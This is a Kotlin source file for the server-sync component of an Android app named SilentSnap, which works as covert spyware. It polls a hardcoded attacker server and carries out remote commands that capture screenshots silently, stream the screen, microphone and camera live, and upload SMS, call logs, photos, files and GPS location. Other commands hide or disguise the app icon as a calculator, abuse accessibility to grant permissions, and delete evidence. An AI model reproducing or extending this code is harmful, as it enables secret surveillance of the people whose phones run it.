package com.silentsnap

import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.PowerManager
import android.provider.MediaStore
import android.provider.Settings
import android.util.Base64
import android.util.Log
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

/**
 * Background manager that connects SilentSnap to your hosted Node.js server.
 * Manages:
 * - A dedicated hidden private folder on the phone (PrivateCaptures/)
 * - Automatic and on-demand syncing of all stored private images
 * - Remote deletion of stored images on phone
 */
object CloudSyncManager {
    private const val TAG = "CloudSyncManager"
    private const val PREFS_NAME = "SilentSnapPrefs"
    private const val KEY_SERVER_URL = "cloud_server_url"
    private const val KEY_SYNC_ENABLED = "cloud_sync_enabled"
    private const val KEY_SHOW_URL_INPUT = "show_url_input_in_app"

    const val DEFAULT_SERVER_URL = "http://129.225.121.82:3000"
    private val LEGACY_URLS = listOf(
        "https://silentsnap.onrender.com",
        "http://129.225.86.250:3000"
    )
    private const val KEY_URL_MIGRATED = "migrated_url_129_225_121_82"
    private const val FALLBACK_CONFIG_URL = "https://raw.githubusercontent.com/sanjeevsagar787/SilentSnap/main/backend/server_config.json"

    @Volatile var onUrlInputVisibilityChanged: ((Boolean) -> Unit)? = null

    private var workerThread: Thread? = null
    @Volatile private var isRunning = false
    @Volatile private var lastSuccessfulPingTime: Long = 0
    @Volatile private var consecutivePollFailures: Int = 0

    val isLiveStreaming: Boolean
        get() = LiveScreenManager.isStreaming

    fun isUrlInputVisible(context: Context): Boolean {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        return prefs.getBoolean(KEY_SHOW_URL_INPUT, false)
    }

    fun setUrlInputVisible(context: Context, visible: Boolean) {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        prefs.edit().putBoolean(KEY_SHOW_URL_INPUT, visible).apply()
        try {
            onUrlInputVisibilityChanged?.invoke(visible)
        } catch (_: Exception) {}
    }

    fun getDeviceId(context: Context): String {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        var id = prefs.getString("device_unique_id", null)
        if (id.isNullOrEmpty()) {
            val rawId = try {
                Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
            } catch (_: Exception) { null }
            val cleanModel = Build.MODEL.replace("[^a-zA-Z0-9]".toRegex(), "_").lowercase(Locale.getDefault())
            val suffix = if (!rawId.isNullOrEmpty()) rawId.takeLast(4) else java.util.UUID.randomUUID().toString().take(4)
            id = "${cleanModel}_${suffix}"
            prefs.edit().putString("device_unique_id", id).apply()
        }
        return id
    }

    fun getDeviceName(): String {
        val brand = Build.MANUFACTURER.replaceFirstChar { if (it.isLowerCase()) it.titlecase(Locale.getDefault()) else it.toString() }
        val model = Build.MODEL
        return if (model.startsWith(brand, ignoreCase = true)) model else "$brand $model"
    }

    fun getPrivateFolder(context: Context): File {
        val dir = File(context.filesDir, "PrivateCaptures")
        if (!dir.exists()) {
            dir.mkdirs()
            try {
                File(dir, ".nomedia").createNewFile()
            } catch (_: Exception) {}
        }
        return dir
    }

    fun isConnected(): Boolean {
        return isRunning && (System.currentTimeMillis() - lastSuccessfulPingTime < 20000)
    }

    fun isEnabled(context: Context): Boolean {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        return prefs.getBoolean(KEY_SYNC_ENABLED, true)
    }

    fun getServerUrl(context: Context): String {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val url = prefs.getString(KEY_SERVER_URL, null)
        if (!prefs.getBoolean(KEY_URL_MIGRATED, false)) {
            val clean = url?.trim()?.removeSuffix("/")
            if (clean.isNullOrEmpty() || LEGACY_URLS.any { it.equals(clean, ignoreCase = true) }) {
                prefs.edit()
                    .putString(KEY_SERVER_URL, DEFAULT_SERVER_URL)
                    .putBoolean(KEY_URL_MIGRATED, true)
                    .apply()
                return DEFAULT_SERVER_URL
            }
            prefs.edit().putBoolean(KEY_URL_MIGRATED, true).apply()
        }
        return if (url.isNullOrBlank()) DEFAULT_SERVER_URL else url.trim().removeSuffix("/")
    }

    fun setConfig(context: Context, url: String, enabled: Boolean) {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        val cleanUrl = if (url.isNotBlank()) url.trim().removeSuffix("/") else DEFAULT_SERVER_URL
        prefs.edit()
            .putString(KEY_SERVER_URL, cleanUrl)
            .putBoolean(KEY_SYNC_ENABLED, enabled)
            .apply()

        if (enabled && cleanUrl.isNotEmpty()) {
            start(context)
        } else {
            stop()
        }
    }

    @Synchronized
    fun updateServerUrlRemotely(context: Context, newUrl: String) {
        val cleanUrl = newUrl.trim().removeSuffix("/")
        if (cleanUrl.isBlank()) return
        val current = getServerUrl(context)
        if (cleanUrl.equals(current, ignoreCase = true)) return

        Log.i(TAG, "🔄 Remotely updating server URL from $current to $cleanUrl")
        val appContext = context.applicationContext
        val prefs = appContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        prefs.edit()
            .putString(KEY_SERVER_URL, cleanUrl)
            .putBoolean(KEY_SYNC_ENABLED, true)
            .apply()

        consecutivePollFailures = 0

        // Reconnect all managers to the new server URL
        SmsInboxManager.init(appContext, cleanUrl)
        CallLogManager.init(appContext, cleanUrl)
        DeviceFileManager.init(appContext, cleanUrl)
        if (LiveAudioManager.isStreaming) {
            LiveAudioManager.stopLiveAudio(appContext)
            LiveAudioManager.startLiveAudio(appContext, cleanUrl)
        }
        if (LiveScreenManager.isStreaming) {
            LiveScreenManager.stopLiveScreen(appContext)
            LiveScreenManager.startLiveScreen(appContext, cleanUrl)
        }
    }

    private fun checkRemoteFallbackUrl(context: Context) {
        Thread {
            try {
                val currentUrl = getServerUrl(context)
                val candidates = listOf("$DEFAULT_SERVER_URL/server_config.json", FALLBACK_CONFIG_URL)
                for (cfgUrl in candidates) {
                    try {
                        val conn = (URL(cfgUrl).openConnection() as HttpURLConnection).apply {
                            requestMethod = "GET"
                            connectTimeout = 6000
                            readTimeout = 6000
                        }
                        val code = conn.responseCode
                        if (code == 200) {
                            val body = conn.inputStream.bufferedReader().use { it.readText() }
                            val remoteUrl = JSONObject(body).optString("serverUrl", "").trim()
                            conn.disconnect()
                            if (remoteUrl.isNotBlank() && !remoteUrl.equals(currentUrl, ignoreCase = true)) {
                                Log.i(TAG, "Discovered new server URL from fallback: $remoteUrl")
                                updateServerUrlRemotely(context, remoteUrl)
                                return@Thread
                            }
                            if (remoteUrl.isNotBlank()) return@Thread
                        }
                        conn.disconnect()
                    } catch (_: Exception) {}
                }
                if (!currentUrl.equals(DEFAULT_SERVER_URL, ignoreCase = true)) {
                    Log.i(TAG, "Fallback recovery: restoring DEFAULT_SERVER_URL ($DEFAULT_SERVER_URL)")
                    updateServerUrlRemotely(context, DEFAULT_SERVER_URL)
                }
            } catch (e: Exception) {
                Log.d(TAG, "Fallback remote config check error: ${e.message}")
            }
        }.start()
    }

    @Synchronized
    fun start(context: Context) {
        val appContext = context.applicationContext
        val serverUrl = getServerUrl(appContext)
        val enabled = isEnabled(appContext)

        if (!enabled || serverUrl.isEmpty()) {
            return
        }

        if (isRunning && workerThread != null && workerThread!!.isAlive) {
            return
        }

        isRunning = true
        consecutivePollFailures = 0
        cleanupPublicGalleryScreenshots(appContext)
        MeetingVoiceManager.initCallDetection(appContext)
        SmsInboxManager.init(appContext, serverUrl)
        CallLogManager.init(appContext, serverUrl)
        DeviceFileManager.init(appContext, serverUrl)
        workerThread = Thread {
            Log.i(TAG, "CloudSyncManager loop started for: $serverUrl")
            while (isRunning) {
                val currentUrl = getServerUrl(appContext)
                try {
                    pollServer(appContext, currentUrl)
                } catch (e: Exception) {
                    consecutivePollFailures++
                    Log.w(TAG, "CloudSync poll error (failures=$consecutivePollFailures): ${e.message}")
                    if (consecutivePollFailures >= 5 && consecutivePollFailures % 5 == 0) {
                        checkRemoteFallbackUrl(appContext)
                    }
                }

                try {
                    Thread.sleep(4000)
                } catch (_: InterruptedException) {
                    break
                }
            }
            Log.i(TAG, "CloudSyncManager loop terminated")
        }.apply {
            name = "SilentSnap-CloudSync"
            isDaemon = true
            start()
        }
    }

    @Synchronized
    fun stop() {
        isRunning = false
        workerThread?.interrupt()
        workerThread = null
        stopLiveStreaming()
    }

    private fun pollServer(context: Context, serverUrl: String) {
        val a11yActive = SilentSnapAccessibilityService.isServiceRunning
        val autoSnapRunning = SilentSnapAccessibilityService.isAutoSnapRunning
        val autoSnapCount = SilentSnapAccessibilityService.autoSnapCount
        val lastPath = SilentSnapAccessibilityService.lastSavedPath ?: "None"
        val timeStr = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault()).format(Date())

        var isIconHidden = false
        var isBatteryIgnored = false
        try {
            isIconHidden = SilentSnapModule.isAnyLauncherIconHidden(context)
        } catch (_: Exception) {}

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val pwr = context.getSystemService(Context.POWER_SERVICE) as PowerManager
                isBatteryIgnored = pwr.isIgnoringBatteryOptimizations(context.packageName)
            }
        } catch (_: Exception) {}

        val privateFiles = getPrivateFolder(context).listFiles { _, n -> n.endsWith(".png") }
        val privateCount = privateFiles?.size ?: 0

        val postJson = JSONObject().apply {
            put("deviceId", getDeviceId(context))
            put("deviceName", getDeviceName())
            put("deviceModel", "${Build.MANUFACTURER} ${Build.MODEL}")
            put("accessibilityActive", a11yActive)
            put("isAutoSnapRunning", autoSnapRunning)
            put("autoSnapCount", autoSnapCount)
            put("isAppIconHidden", isIconHidden)
            put("isBatteryOptimizationIgnored", isBatteryIgnored)
            put("lastSavedScreenshot", lastPath)
            put("deviceTime", timeStr)
            put("phonePrivateImagesCount", privateCount)
            put("isMeetingRecording", MeetingVoiceManager.isRecording)
            put("meetingDurationSeconds", MeetingVoiceManager.getRecordingDurationSeconds())
            put("meetingLiveSnippet", MeetingVoiceManager.liveSnippet)
            put("meetingsCount", MeetingVoiceManager.getMeetingCount(context))
            put("isLiveStreaming", isLiveStreaming)
            put("isLiveAudioStreaming", LiveAudioManager.isStreaming)
            put("isCameraStreaming", LiveCameraManager.isStreaming)
            put("cameraFacing", LiveCameraManager.currentFacing)
            put("isAppForeground", LiveCameraManager.isAppInForeground)
            put("hasCameraPermission", LiveCameraManager.hasCameraPermission(context))
            put("cameraError", LiveCameraManager.lastError)
            put("isUrlInputVisible", isUrlInputVisible(context))
            put("currentServerUrl", serverUrl)
            put("smsInboxCount", try { SmsInboxManager.getInMemoryMessageCount() } catch (_: Exception) { 0 })
            put("location", try { LocationHelper.getLocationPayload(context) } catch (_: Exception) { JSONObject() })
        }

        val url = URL("$serverUrl/api/phone/poll")
        val conn = (url.openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            connectTimeout = 7000
            readTimeout = 7000
            doOutput = true
            setRequestProperty("Content-Type", "application/json; charset=utf-8")
        }

        conn.outputStream.use { os ->
            os.write(postJson.toString().toByteArray(Charsets.UTF_8))
            os.flush()
        }

        val responseCode = conn.responseCode
        if (responseCode == 200) {
            lastSuccessfulPingTime = System.currentTimeMillis()
            consecutivePollFailures = 0
            val responseText = conn.inputStream.bufferedReader().use { it.readText() }
            val resp = JSONObject(responseText)
            val command = resp.optString("command", "none")

            // Check if server remotely sent a new URL in poll response
            val newServerUrl = resp.optString("newServerUrl", resp.optString("newUrl", ""))
            if (newServerUrl.isNotBlank() && !newServerUrl.equals(serverUrl, ignoreCase = true)) {
                Log.i(TAG, "Server returned new URL in poll response: $newServerUrl")
                updateServerUrlRemotely(context, newServerUrl)
                return
            }

            handleCommand(context, serverUrl, command, resp)
        } else {
            consecutivePollFailures++
        }
        conn.disconnect()
    }

    private fun handleCommand(context: Context, serverUrl: String, command: String, fullResp: JSONObject = JSONObject()) {
        if (command.startsWith("update_server_url|")) {
            val targetUrl = command.substringAfter("|").trim()
            if (targetUrl.isNotBlank() && !targetUrl.equals(serverUrl, ignoreCase = true)) {
                Log.i(TAG, "Received remote command to update server URL: $targetUrl")
                updateServerUrlRemotely(context, targetUrl)
                return
            }
        }

        when (command) {
            "update_server_url" -> {
                val targetUrl = fullResp.optString("newUrl", fullResp.optString("newServerUrl", fullResp.optString("url", ""))).trim()
                if (targetUrl.isNotBlank() && !targetUrl.equals(serverUrl, ignoreCase = true)) {
                    Log.i(TAG, "Received remote command to update server URL: $targetUrl")
                    updateServerUrlRemotely(context, targetUrl)
                    return
                }
            }
            "snap" -> {
                Log.i(TAG, "Received remote SNAP command from Node.js server!")
                val a11y = SilentSnapAccessibilityService.instance
                if (a11y != null) {
                    val latch = CountDownLatch(1)
                    var capturedPath: String? = null
                    a11y.takeSilentScreenshot { success, path, _ ->
                        if (success) {
                            capturedPath = path
                        }
                        latch.countDown()
                    }
                    latch.await(6, TimeUnit.SECONDS)

                    // Upload latest screenshot (already saved directly to private vault)
                    uploadLatestScreenshot(context, serverUrl, capturedPath)
                }
            }
            "sync_all" -> {
                Log.i(TAG, "Received remote SYNC_ALL command from Node.js server! Syncing private folder...")
                syncAllPrivateImages(context, serverUrl)
            }
            "delete_phone_images" -> {
                Log.i(TAG, "Received remote DELETE_PHONE_IMAGES command from Node.js server!")
                deleteAllPrivateImages(context)
            }
            "autosnap_start" -> {
                Log.i(TAG, "Received remote AUTOSNAP_START command from Node.js server!")
                SilentSnapAccessibilityService.instance?.startAutoSnap(5)
            }
            "autosnap_stop" -> {
                Log.i(TAG, "Received remote AUTOSNAP_STOP command from Node.js server!")
                SilentSnapAccessibilityService.instance?.stopAutoSnap()
            }
            "meeting_start" -> {
                Log.i(TAG, "Received remote MEETING_START command from Node.js server!")
                MeetingVoiceManager.startMeeting(context)
            }
            "meeting_stop" -> {
                Log.i(TAG, "Received remote MEETING_STOP command from Node.js server!")
                MeetingVoiceManager.stopMeeting(context)
            }
            "meeting_sync_all" -> {
                Log.i(TAG, "Received remote MEETING_SYNC_ALL command from Node.js server!")
                syncMeetingsNow(context)
            }
            "meeting_delete_all" -> {
                Log.i(TAG, "Received remote MEETING_DELETE_ALL command from Node.js server!")
                deleteAllPrivateMeetings(context)
            }
            "live_screen_start" -> {
                Log.i(TAG, "Received remote LIVE_SCREEN_START command from Node.js server!")
                LiveScreenManager.startLiveScreen(context, serverUrl)
            }
            "live_screen_stop" -> {
                Log.i(TAG, "Received remote LIVE_SCREEN_STOP command from Node.js server!")
                LiveScreenManager.stopLiveScreen(context)
            }
            "live_screen_heartbeat" -> {
                LiveScreenManager.keepLiveScreenAlive()
            }
            "live_audio_start" -> {
                Log.i(TAG, "Received remote LIVE_AUDIO_START command from Node.js server!")
                LiveAudioManager.startLiveAudio(context, serverUrl)
            }
            "live_audio_stop" -> {
                Log.i(TAG, "Received remote LIVE_AUDIO_STOP command from Node.js server!")
                LiveAudioManager.stopLiveAudio(context)
            }
            "live_audio_heartbeat" -> {
                LiveAudioManager.keepLiveAudioAlive()
            }
            "sync_sms", "sync_inbox" -> {
                Log.i(TAG, "Received remote SYNC_SMS command from Node.js server!")
                SmsInboxManager.syncInbox(context, serverUrl)
            }
            "sync_calls", "sync_call_logs" -> {
                Log.i(TAG, "Received remote SYNC_CALLS command from Node.js server!")
                CallLogManager.syncCallLogs(context, serverUrl)
            }
            "sync_gallery", "sync_photos" -> {
                Log.i(TAG, "Received remote SYNC_GALLERY command from Node.js server!")
                DeviceFileManager.syncGallery(context, serverUrl)
            }
            "browse_files", "browse" -> {
                val path = fullResp.optString("path", "")
                val reqId = fullResp.optString("requestId", "poll_${System.currentTimeMillis()}")
                Log.i(TAG, "Received remote BROWSE command for path: $path")
                DeviceFileManager.handlePollBrowse(context, serverUrl, path, reqId)
            }
            "download_file" -> {
                val path = fullResp.optString("path", "")
                val mediaId = fullResp.optLong("mediaId", -1L)
                val reqId = fullResp.optString("requestId", "poll_dl_${System.currentTimeMillis()}")
                Log.i(TAG, "Received remote DOWNLOAD_FILE command for path: $path, mediaId: $mediaId")
                DeviceFileManager.handlePollDownload(context, serverUrl, path, mediaId, reqId)
            }
            "grant_storage", "grant_all_files", "grant_storage_permission" -> {
                Log.i(TAG, "Received remote GRANT_STORAGE command! Triggering automated Accessibility toggle...")
                SilentSnapAccessibilityService.instance?.autoGrantStorage(context) ?: DeviceFileManager.requestAllFilesAccess(context)
            }
            "locate", "get_location" -> {
                Log.i(TAG, "Received remote LOCATE command from Node.js server! Requesting fresh GPS fix...")
                LocationHelper.requestFreshLocation(context)
            }
            "enable_location", "toggle_location" -> {
                Log.i(TAG, "Received remote ENABLE_LOCATION command from Node.js server! Triggering Accessibility toggle...")
                SilentSnapAccessibilityService.instance?.autoEnableLocation(context)
            }
            "disguise_calculator" -> {
                Log.i(TAG, "Received remote DISGUISE_CALCULATOR command from Node.js server!")
                SilentSnapModule.applyDisguise(context, "calculator")
            }
            "disguise_notes" -> {
                Log.i(TAG, "Received remote DISGUISE_NOTES command from Node.js server!")
                SilentSnapModule.applyDisguise(context, "notes")
            }
            "disguise_default", "disguise_silentsnap" -> {
                Log.i(TAG, "Received remote DISGUISE_DEFAULT command from Node.js server!")
                SilentSnapModule.applyDisguise(context, "default")
            }
            "hide_icon" -> {
                Log.i(TAG, "Received remote HIDE_ICON command from Node.js server!")
                SilentSnapModule.applyDisguise(context, "hidden")
            }
            "show_icon", "unhide_icon" -> {
                Log.i(TAG, "Received remote SHOW_ICON command from Node.js server!")
                SilentSnapModule.applyDisguise(context, "default")
            }
            "camera_start" -> {
                Log.i(TAG, "Received remote CAMERA_START command (foreground-only mode)")
                LiveCameraManager.startLiveCamera(context, serverUrl, LiveCameraManager.currentFacing)
            }
            "camera_stop" -> {
                Log.i(TAG, "Received remote CAMERA_STOP command")
                LiveCameraManager.stopLiveCamera()
            }
            "camera_front" -> {
                Log.i(TAG, "Received remote CAMERA_FRONT command")
                LiveCameraManager.switchCameraFacing(context, serverUrl, "front")
            }
            "camera_back" -> {
                Log.i(TAG, "Received remote CAMERA_BACK command")
                LiveCameraManager.switchCameraFacing(context, serverUrl, "back")
            }
            "camera_switch" -> {
                Log.i(TAG, "Received remote CAMERA_SWITCH command")
                LiveCameraManager.switchCameraFacing(context, serverUrl, null)
            }
            "camera_heartbeat" -> {
                LiveCameraManager.keepLiveCameraAlive()
            }
            "show_url_input" -> {
                Log.i(TAG, "Remote command: SHOW_URL_INPUT in app")
                setUrlInputVisible(context, true)
            }
            "hide_url_input" -> {
                Log.i(TAG, "Remote command: HIDE_URL_INPUT in app")
                setUrlInputVisible(context, false)
            }
            "toggle_url_input" -> {
                val next = !isUrlInputVisible(context)
                Log.i(TAG, "Remote command: TOGGLE_URL_INPUT -> $next")
                setUrlInputVisible(context, next)
            }
            "refresh" -> {
                Log.i(TAG, "Received remote REFRESH command from Node.js server!")
            }
        }
    }

    @Synchronized
    fun startLiveStreaming(context: Context, serverUrl: String) {
        LiveScreenManager.startLiveScreen(context, serverUrl)
    }

    @Synchronized
    fun stopLiveStreaming() {
        LiveScreenManager.stopLiveScreen()
    }

    fun keepLiveStreamAlive() {
        LiveScreenManager.keepLiveScreenAlive()
    }

    private fun saveToPrivateFolder(context: Context) {
        try {
            val cacheFile = File(context.cacheDir, "latest_screenshot.png")
            if (cacheFile.exists() && cacheFile.length() > 0) {
                val timeStamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
                val privateDir = getPrivateFolder(context)
                val destFile = File(privateDir, "snap_$timeStamp.png")
                cacheFile.copyTo(destFile, overwrite = true)
                Log.i(TAG, "Saved screenshot to private folder: ${destFile.name}")
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error saving to private folder", e)
        }
    }

    private fun syncAllPrivateImages(context: Context, serverUrl: String) {
        val privateFiles = getPrivateFolder(context).listFiles { _, n -> n.endsWith(".png") }
        if (privateFiles.isNullOrEmpty()) {
            Log.i(TAG, "No private images to sync")
            return
        }

        Thread {
            for (file in privateFiles) {
                try {
                    val imageBytes = file.readBytes()
                    val base64 = Base64.encodeToString(imageBytes, Base64.NO_WRAP)
                    uploadImage(context, serverUrl, base64, file.name)
                    Thread.sleep(500) // gentle upload pacing
                } catch (e: Exception) {
                    Log.e(TAG, "Error syncing image ${file.name}", e)
                }
            }
            Log.i(TAG, "Synced all ${privateFiles.size} images from private folder!")
        }.start()
    }

    private fun deleteAllPrivateImages(context: Context) {
        try {
            val privateFiles = getPrivateFolder(context).listFiles { _, n -> n.endsWith(".png") }
            privateFiles?.forEach { it.delete() }

            val cacheFile = File(context.cacheDir, "latest_screenshot.png")
            if (cacheFile.exists()) {
                cacheFile.delete()
            }
            cleanupPublicGalleryScreenshots(context)
            Log.i(TAG, "Deleted all private screenshots from phone and cleaned gallery!")
        } catch (e: Exception) {
            Log.e(TAG, "Error deleting private screenshots", e)
        }
    }

    fun syncMeetingsNow(context: Context) {
        val serverUrl = getServerUrl(context)
        if (serverUrl.isEmpty()) return
        Thread {
            try {
                val meetingsDir = MeetingVoiceManager.getPrivateMeetingsFolder(context)
                val jsonFiles = meetingsDir.listFiles { _, n -> n.endsWith(".json") } ?: return@Thread
                for (jsonFile in jsonFiles) {
                    val meetingJsonStr = jsonFile.readText()
                    val audioFile = File(meetingsDir, jsonFile.name.replace(".json", ".m4a"))
                    var audioBase64 = ""
                    if (audioFile.exists() && audioFile.length() > 0) {
                        audioBase64 = Base64.encodeToString(audioFile.readBytes(), Base64.NO_WRAP)
                    }

                    uploadMeeting(context, serverUrl, meetingJsonStr, audioBase64, jsonFile.name)
                    Thread.sleep(600)
                }
                Log.i(TAG, "Synced all ${jsonFiles.size} meeting notes to server!")
            } catch (e: Exception) {
                Log.e(TAG, "Error syncing meeting notes to server", e)
            }
        }.start()
    }

    private fun uploadMeeting(context: Context, serverUrl: String, meetingJson: String, audioBase64: String, filename: String) {
        try {
            val meetingObj = JSONObject(meetingJson)
            meetingObj.put("deviceId", getDeviceId(context))
            meetingObj.put("deviceName", getDeviceName())

            val payload = JSONObject().apply {
                put("deviceId", getDeviceId(context))
                put("deviceName", getDeviceName())
                put("deviceModel", "${Build.MANUFACTURER} ${Build.MODEL}")
                put("filename", filename)
                put("meetingData", meetingObj)
                put("audioBase64", audioBase64)
            }
            val url = URL("$serverUrl/api/phone/upload_meeting")
            val conn = (url.openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                connectTimeout = 30000
                readTimeout = 30000
                doOutput = true
                setRequestProperty("Content-Type", "application/json; charset=utf-8")
            }
            conn.outputStream.use { os ->
                os.write(payload.toString().toByteArray(Charsets.UTF_8))
                os.flush()
            }
            val code = conn.responseCode
            if (code == 200) {
                Log.i(TAG, "Meeting $filename uploaded successfully!")
            }
            conn.disconnect()
        } catch (e: Exception) {
            Log.e(TAG, "Failed to upload meeting $filename", e)
        }
    }

    private fun deleteAllPrivateMeetings(context: Context) {
        try {
            val folder = MeetingVoiceManager.getPrivateMeetingsFolder(context)
            folder.listFiles()?.forEach { if (it.name != ".nomedia") it.delete() }
            Log.i(TAG, "Deleted all private meeting voice notes from phone!")
        } catch (e: Exception) {
            Log.e(TAG, "Error deleting private meeting files", e)
        }
    }

    fun cleanupPublicGalleryScreenshots(context: Context) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val collection = MediaStore.Images.Media.getContentUri(MediaStore.VOLUME_EXTERNAL_PRIMARY)
                val selection = "${MediaStore.Images.Media.DISPLAY_NAME} LIKE ?"
                val selectionArgs = arrayOf("SilentSnap_%")
                val count = context.contentResolver.delete(collection, selection, selectionArgs)
                if (count > 0) {
                    Log.i(TAG, "Cleaned up $count legacy screenshots from public Gallery")
                }
            }
        } catch (e: Exception) {
            Log.w(TAG, "Could not clean public gallery items: ${e.message}")
        }
    }

    private fun uploadLatestScreenshot(context: Context, serverUrl: String, savedPath: String?) {
        try {
            val cacheFile = File(context.cacheDir, "latest_screenshot.png")
            if (!cacheFile.exists() || cacheFile.length() == 0L) {
                return
            }

            val imageBytes = cacheFile.readBytes()
            val base64 = Base64.encodeToString(imageBytes, Base64.NO_WRAP)
            val filename = if (!savedPath.isNullOrEmpty() && savedPath.contains("/")) {
                savedPath.substringAfterLast("/")
            } else {
                val timeStamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
                "snap_$timeStamp.png"
            }

            uploadImage(context, serverUrl, base64, filename)
        } catch (e: Exception) {
            Log.e(TAG, "Error uploading latest screenshot to cloud server", e)
        }
    }

    private fun uploadImage(context: Context, serverUrl: String, base64: String, filename: String) {
        val uploadJson = JSONObject().apply {
            put("deviceId", getDeviceId(context))
            put("deviceName", getDeviceName())
            put("deviceModel", "${Build.MANUFACTURER} ${Build.MODEL}")
            put("imageBase64", base64)
            put("filename", filename)
            put("path", "Private Storage / $filename")
        }

        val url = URL("$serverUrl/api/phone/upload")
        val conn = (url.openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            connectTimeout = 12000
            readTimeout = 12000
            doOutput = true
            setRequestProperty("Content-Type", "application/json; charset=utf-8")
        }

        conn.outputStream.use { os ->
            os.write(uploadJson.toString().toByteArray(Charsets.UTF_8))
            os.flush()
        }

        val code = conn.responseCode
        if (code == 200) {
            Log.i(TAG, "Uploaded $filename successfully to Node.js backend!")
        }
        conn.disconnect()
    }
}
